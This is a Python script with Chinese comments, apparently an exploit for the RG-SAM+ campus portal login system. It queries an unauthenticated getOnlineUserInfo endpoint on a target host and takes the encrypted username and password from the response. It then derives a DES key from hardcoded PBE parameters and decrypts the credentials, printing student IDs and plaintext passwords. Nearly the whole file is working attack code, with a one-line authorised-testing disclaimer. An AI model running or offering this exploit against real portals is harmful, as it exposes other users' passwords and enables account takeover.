#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
RG-SAM+ Portal 认证系统 — PBE 解密全过程演示

支持三种输入方式：

  方式1：联网模式 — 自动请求 getOnlineUserInfo 接口获取数据
    python pbe_decrypt_demo.py <IP>
    python pbe_decrypt_demo.py <IP>:<port>

  方式2：selfUrl 模式 — 直接输入 selfUrl 链接，跳过联网请求
    python pbe_decrypt_demo.py
    然后选择 2，粘贴 selfUrl

  方式3：手动模式 — 直接输入加密的 name 和 password hex
    python pbe_decrypt_demo.py
    然后选择 3，粘贴密文

流程:
    第1步：获取加密数据（联网/selfUrl/手动）
    第2步：PBE 参数解析 + 密钥派生 → 推导 DES 密钥和 IV
    第3步：DES-CBC 解密 + 去除 PKCS5 填充 → 输出明文

免责声明: 仅供授权的安全测试使用。
"""

import sys
import json
import hashlib
import binascii
import urllib.request
import urllib.parse

# ============================================================
# PBE 参数（硬编码，全国通用）
# 来源：Portal 前端 JS 文件中明文硬编码
# ============================================================
PBE_KEY_DISPLAY = "12"    # 
PBE_KEY = "12"            # 运行时使用的真实密钥
PBE_SALT = b'\xc7\x73\x21\x8c\x7e\xc8\xee\x99'   # 固定 8 字节
PBE_ITERATIONS = 20       # 固定迭代次数


def step1_menu() -> dict:
    """
    ===== 第1步：获取加密数据 =====

    三种获取方式:
      1. 联网自动获取 — 请求 getOnlineUserInfo 接口
      2. 粘贴 selfUrl — 从 URL 中解析加密参数
      3. 手动输入 — 直接输入 name 和 password 的 hex 密文
    """
    print()
    print("=" * 60)
    print("第1步：获取加密数据")
    print("=" * 60)
    print("""
  请选择输入方式:

    [1] 联网获取 — 请求目标 Portal 的 getOnlineUserInfo 接口
    [2] 粘贴 selfUrl — 从已有的 selfUrl 中解析密文
    [3] 手动输入 — 直接贴 name 和 password 的 hex 密文
    """)
    
    choice = input("请选择 (1/2/3): ").strip()
    
    if choice == "1":
        return step1_network()
    elif choice == "2":
        return step1_selfurl()
    elif choice == "3":
        return step1_manual()
    else:
        print("[-] 无效选择，默认使用手动模式")
        return step1_manual()


def step1_network() -> dict:
    """
    方式1：联网模式
    请求 getOnlineUserInfo 接口（空 userIndex），返回当前在线用户信息。
    此接口不验证调用者身份，这是致命的未授权访问漏洞（V-001）。
    """
    raw = input("目标IP: ").strip()
    target, port = parse_target(raw)
    url = f"http://{target}:{port}/eportal/InterFace.do"
    params = {"method": "getOnlineUserInfo", "userIndex": ""}
    full_url = f"{url}?{urllib.parse.urlencode(params)}"
    
    print(f"\n  [-] 请求: GET {full_url}")
    print(f"  [-] 参数: userIndex= (空) — 关键！不传即可")
    
    try:
        req = urllib.request.Request(full_url)
        with urllib.request.urlopen(req, timeout=10) as resp:
            raw_data = resp.read().decode('utf-8', errors='replace')
            data = json.loads(raw_data)
    except Exception as e:
        print(f"  [!] 联网失败: {e}")
        print("  [!] 试试方式2或3")
        return step1_selfurl()
    
    if data.get("result") != "success":
        print(f"  [-] 没有在线用户 (result: {data.get('result')})")
        print("  [!] 试试方式2或3")
        return step1_selfurl()
    
    print(f"  [+] HTTP 200 ✅")
    self_url = data.get("selfUrl", "")
    
    # 解析 selfUrl
    parsed = urllib.parse.urlparse(self_url)
    query_args = urllib.parse.parse_qs(parsed.query)
    name_enc = query_args.get("name", [""])[0]
    pwd_enc = query_args.get("password", [""])[0]
    
    print(f"  [+] 用户: {data.get('userName', '')}  (学号: {data.get('userId', '')})")
    print(f"  [+] IP:   {data.get('userIp', '')}")
    print(f"  [+] name: {name_enc} ({len(name_enc)//2} 字节)")
    print(f"  [+] password: {pwd_enc} ({len(pwd_enc)//2} 字节)")
    
    return {"name_enc": name_enc, "pwd_enc": pwd_enc,
            "user_name": data.get("userName", ""),
            "user_id": data.get("userId", "")}


def step1_selfurl() -> dict:
    """
    方式2：selfUrl 模式
    直接粘贴完整的 selfUrl，脚本自动从中提取密文。
    适用于：已有抓包数据/离线分析。
    """
    print()
    print("  粘贴 selfUrl（完整的 URL 链接，包含 name 和 password 参数）:")
    self_url = input("  selfUrl: ").strip()
    
    if not self_url.startswith("http"):
        self_url = "http://" + self_url
    
    parsed = urllib.parse.urlparse(self_url)
    query_args = urllib.parse.parse_qs(parsed.query)
    name_enc = query_args.get("name", [""])[0]
    pwd_enc = query_args.get("password", [""])[0]
    channel = query_args.get("channel", [""])[0]
    
    if not name_enc and not pwd_enc:
        print("  [!] 未找到 name 或 password 参数，试试手动模式")
        return step1_manual()
    
    print(f"  [+] 解析成功:")
    print(f"      channel: {channel}")
    print(f"      name:    {name_enc} ({len(name_enc)//2} 字节)")
    print(f"      password: {pwd_enc} ({len(pwd_enc)//2} 字节)")
    if channel:
        print(f"      channel解码: '{binascii.a2b_base64(channel).decode()}' (base64)")
    
    return {"name_enc": name_enc, "pwd_enc": pwd_enc,
            "user_name": "", "user_id": ""}


def step1_manual() -> dict:
    """
    方式3：手动模式
    直接输入加密的 name 和 password 的 hex 字符串。
    """
    print()
    name_enc = input("  加密的学号 (name hex): ").strip()
    pwd_enc = input("  加密的密码 (password hex): ").strip()
    
    if not name_enc or not pwd_enc:
        print("  [!] 请提供完整的 name 和 password")
        return step1_manual()
    
    print(f"  [+] name: {name_enc} ({len(name_enc)//2} 字节)")
    print(f"  [+] password: {pwd_enc} ({len(pwd_enc)//2} 字节)")
    
    return {"name_enc": name_enc, "pwd_enc": pwd_enc,
            "user_name": "", "user_id": ""}


def step2_derive_des_key() -> tuple:
    """
    ===== 第2步：PBE 密钥派生（PBKDF1） =====

    原理：PBEWithMD5AndDES 使用 PBKDF1 从口令和盐值推导 DES 密钥和 IV。
    
    推导过程:
      D0  = MD5(key || salt)          # 第0次
      D1  = MD5(D0)                    # 第1次
      D2  = MD5(D1)                    # 第2次
      ...
      D19 = MD5(D18)                  # 第20次迭代

      取 D19 的前 16 字节:
        [0:8]  = DES 密钥
        [8:16] = DES IV

    参数来源：
      三个参数全部明文写在 Portal 前端 JS 文件中。
    """
    print()
    print("=" * 60)
    print("第2步：PBE 密钥派生（PBKDF1 + MD5 × 20）")
    print("=" * 60)
    
    print(f"""
  算法:    PBEWithMD5AndDES (Java JCE 标准)
  密钥:    {PBE_KEY_DISPLAY}
  Salt:    {binascii.hexlify(PBE_SALT).decode()}
  迭代:    {PBE_ITERATIONS} 次

  推导过程:
""")
    
    input_data = PBE_KEY.encode() + PBE_SALT
    print(f"  输入 = KEY || SALT")
    print(f"       = {binascii.hexlify(input_data).decode()}")
    print()
    
    h = hashlib.md5(input_data).digest()
    print(f"  D0  = MD5(KEY || SALT) = {binascii.hexlify(h).decode()}")
    
    for i in range(1, PBE_ITERATIONS):
        h = hashlib.md5(h).digest()
        if i < 3 or i >= PBE_ITERATIONS - 3:
            print(f"  D{i:2d} = MD5(D{i-1:2d}) = {binascii.hexlify(h).decode()}")
        elif i == 3:
            print(f"  ... (中间 {PBE_ITERATIONS - 6} 次省略) ...")
    
    des_key = h[:8]
    des_iv = h[8:16]
    
    print(f"""
  D19 = {binascii.hexlify(h[:16]).decode()}

  拆分为:
    DES Key: {binascii.hexlify(des_key).decode()}
    DES IV:  {binascii.hexlify(des_iv).decode()}
""")
    
    return des_key, des_iv


def step3_decrypt(hex_data: str, des_key: bytes, des_iv: bytes, label: str) -> str:
    """
    ===== 第3步：DES-CBC 解密 + PKCS5 去填充 =====

    DES-CBC 解密过程：
      中间值_i = DES_DECRYPT(密钥, 密文块_i)
      明文块_1 = 中间值_1 XOR IV
      明文块_i = 中间值_i XOR 密文块_{i-1}

    PKCS5 去填充：
      明文的最后一个字节的值 N 表示填充了 N 个字节。
      例如：...04040404 → 去掉末尾 4 个 0x04
    """
    from Crypto.Cipher import DES
    from Crypto.Util.Padding import unpad
    
    print()
    print("=" * 60)
    print(f"第3步：DES-CBC 解密 — {label}")
    print("=" * 60)
    
    try:
        ciphertext = binascii.unhexlify(hex_data)
    except Exception as e:
        print(f"  [!] hex 解码失败: {e}")
        return "解密失败"
    
    block_count = len(ciphertext) // 8
    print(f"\n  密文: {len(ciphertext)} 字节 = {block_count} 个 DES 块")
    for i in range(block_count):
        block = ciphertext[i*8:(i+1)*8]
        print(f"    块{i+1}: {binascii.hexlify(block).decode()}")
    
    cipher = DES.new(des_key, DES.MODE_CBC, des_iv)
    decrypted = cipher.decrypt(ciphertext)
    
    print(f"\n  原始解密输出 ({len(decrypted)} 字节):")
    hex_out = binascii.hexlify(decrypted).decode()
    
    # 显示每个字节
    parts = []
    for i in range(0, len(hex_out), 2):
        b = int(hex_out[i:i+2], 16)
        if 0x20 <= b <= 0x7e:
            parts.append(f"'{chr(b)}'=0x{b:02x}")
        else:
            parts.append(f"\\x{b:02x}")
    print(f"  {', '.join(parts)}")
    
    padding_byte = decrypted[-1]
    plaintext = decrypted[:-padding_byte]
    
    print(f"\n  末尾 0x{padding_byte:02x} × {padding_byte} = PKCS5 填充")
    print(f"  去掉填充 → {len(plaintext)} 字节")
    
    result = plaintext.decode('utf-8', errors='replace')
    print(f"  明文: {result}")
    
    return result


def parse_target(raw: str) -> tuple:
    """解析 IP:PORT 或 IP PORT 格式"""
    raw = raw.strip()
    if ':' in raw:
        parts = raw.split(':')
        return parts[0], int(parts[1])
    parts = raw.split()
    if len(parts) >= 2:
        return parts[0], int(parts[1])
    return raw, 80


def check_dependencies():
    """检查 pycryptodome 是否安装"""
    try:
        from Crypto.Cipher import DES
        from Crypto.Util.Padding import unpad
        return True
    except ImportError:
        print("[-] 需要 pycryptodome: pip install pycryptodome")
        return False


if __name__ == '__main__':
    if not check_dependencies():
        sys.exit(1)
    
    print()
    print("╔" + "═" * 58 + "╗")
    print("║   RG-SAM+ Portal PBE 解密全过程演示                      ║")
    print("║   三步走：获取数据 → 密钥派生 → 解密                     ║")
    print("╚" + "═" * 58 + "╝")
    
    # 如果命令行有参数，直接走联网模式
    if len(sys.argv) >= 2:
        raw_ip = sys.argv[1]
        port = int(sys.argv[2]) if len(sys.argv) >= 3 else 80
        target, port = parse_target(raw_ip) if ':' in raw_ip else (raw_ip, port)
        encrypted = step1_network_from_args(target, port)
    else:
        encrypted = step1_menu()
    
    if not encrypted or not encrypted.get("name_enc"):
        print("\n[-] 没有可用的加密数据，退出")
        sys.exit(1)
    
    # 第2步：密钥派生
    des_key, des_iv = step2_derive_des_key()
    
    # 第3步：解密（先解两个字段，再自动识别学号/密码）
    raw_a = step3_decrypt(encrypted["name_enc"], des_key, des_iv, "字段1(name)")
    raw_b = step3_decrypt(encrypted["pwd_enc"], des_key, des_iv, "字段2(password)")
    
    # 自动识别：学号是全数字，密码含字母
    if raw_a.isdigit():
        student_id, password = raw_a, raw_b
    elif raw_b.isdigit():
        student_id, password = raw_b, raw_a
        #print("name/password 参数位置调换，自动修正")
    else:
        student_id, password = raw_a, raw_b
        print("\n  [*] 无法自动识别，按参数名输出")
    
    # 结果
    print()
    print("=" * 60)
    print("解密结果")
    print("=" * 60)
    print(f"""
  学号:     {student_id}
  密码:     {password}

""")


def step1_network_from_args(target: str, port: int) -> dict:
    """命令行带参数时的联网模式"""
    url = f"http://{target}:{port}/eportal/InterFace.do"
    params = {"method": "getOnlineUserInfo", "userIndex": ""}
    full_url = f"{url}?{urllib.parse.urlencode(params)}"
    
    print("=" * 60)
    print("第1步：联网获取 getOnlineUserInfo")
    print("=" * 60)
    print(f"\n  目标: {target}:{port}")
    print(f"  接口: {full_url}")
    
    try:
        req = urllib.request.Request(full_url)
        with urllib.request.urlopen(req, timeout=10) as resp:
            raw_data = resp.read().decode('utf-8', errors='replace')
            data = json.loads(raw_data)
    except Exception as e:
        print(f"\n  [!] 联网失败: {e}")
        print("  试试不带参数运行，选择方式2/3")
        return None
    
    if data.get("result") != "success":
        print(f"\n  [-] 没有在线用户")
        return None
    
    print(f"  [+] 成功 ✅")
    self_url = data.get("selfUrl", "")
    parsed = urllib.parse.urlparse(self_url)
    query_args = urllib.parse.parse_qs(parsed.query)
    
    enc = {
        "name_enc": query_args.get("name", [""])[0],
        "pwd_enc": query_args.get("password", [""])[0],
        "user_name": data.get("userName", ""),
        "user_id": data.get("userId", ""),
    }
    
    print(f"  [+] 用户: {enc['user_name']} (学号: {enc['user_id']})")
    print(f"  [+] name: {enc['name_enc']}")
    print(f"  [+] password: {enc['pwd_enc']}")
    
    return enc
